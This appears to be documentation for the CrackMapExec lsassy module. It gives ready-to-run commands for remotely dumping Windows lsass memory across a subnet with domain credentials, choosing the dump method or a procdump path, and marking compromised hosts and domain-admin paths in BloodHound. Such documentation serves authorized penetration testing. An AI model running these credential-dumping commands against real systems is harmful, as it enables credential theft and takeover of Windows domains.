# Advanced Usage

## Dump method

By default, this module uses `rundll32.exe` with `comsvcs.dll` DLL to dump lsass process on the remote host, with method **1** of lsassy (`lsassy -h` for more details)

If you want to specify the dumping method, use the `METHOD` option

```bash
cme smb 10.10.0.0/24 -d adsec.local -u jsnow -p Winter_is_coming -M lsassy -o METHOD=3
```

If you're using a method that requires procdump, you can specify procdump location with `PROCDUMP_PATH` option.

```bash
cme smb 10.10.0.0/24 -d adsec.local -u jsnow -p Winter_is_coming -M lsassy -o METHOD=2 PROCDUMP_PATH=/opt/Sysinternals/procdump.exe
```
## Dump name

By default, lsass dump name is randomly generated. If you want to specify a dump name, you can use `REMOTE_LSASS_DUMP` option.

```bash
cme smb 10.10.0.0/24 -d adsec.local -u jsnow -p Winter_is_coming -M lsassy -o REMOTE_LSASS_DUMP=LSASSY_DUMP.dmp
```

## BloodHound

You can set BloodHound integration using `-o BLOODHOUND=True` flag. This flag enables different checks :
* Set "owned" on BloodHound computer nodes that are compromised
* Detect compromised users that have a **path to domain admin**

```bash
cme smb 10.10.0.0/24 -d adsec.local -u jsnow -p Winter_is_coming -M lsassy -o BLOODHOUND=True
```

You can check available options using

```
cme smb 10.10.0.0/24 -d adsec.local -u jsnow -p Winter_is_coming -M lsassy --options
[*] lsassy module options:

            METHOD              Method to use to dump procdump with lsassy. See lsassy -h for more details
            REMOTE_LSASS_DUMP   Name of the remote lsass dump (default: Random)
            PROCDUMP_PATH       Path to procdump on attacker host (Required for method 2)
            BLOODHOUND          Enable Bloodhound integration (default: false)
            NEO4JURI            URI for Neo4j database (default: 127.0.0.1)
            NEO4JPORT           Listeninfg port for Neo4j database (default: 7687)
            NEO4JUSER           Username for Neo4j database (default: 'neo4j')
            NEO4JPASS           Password for Neo4j database (default: 'neo4j')
            WITHOUT_EDGES       List of black listed edges (example: 'SQLAdmin,CanRDP', default: '')

```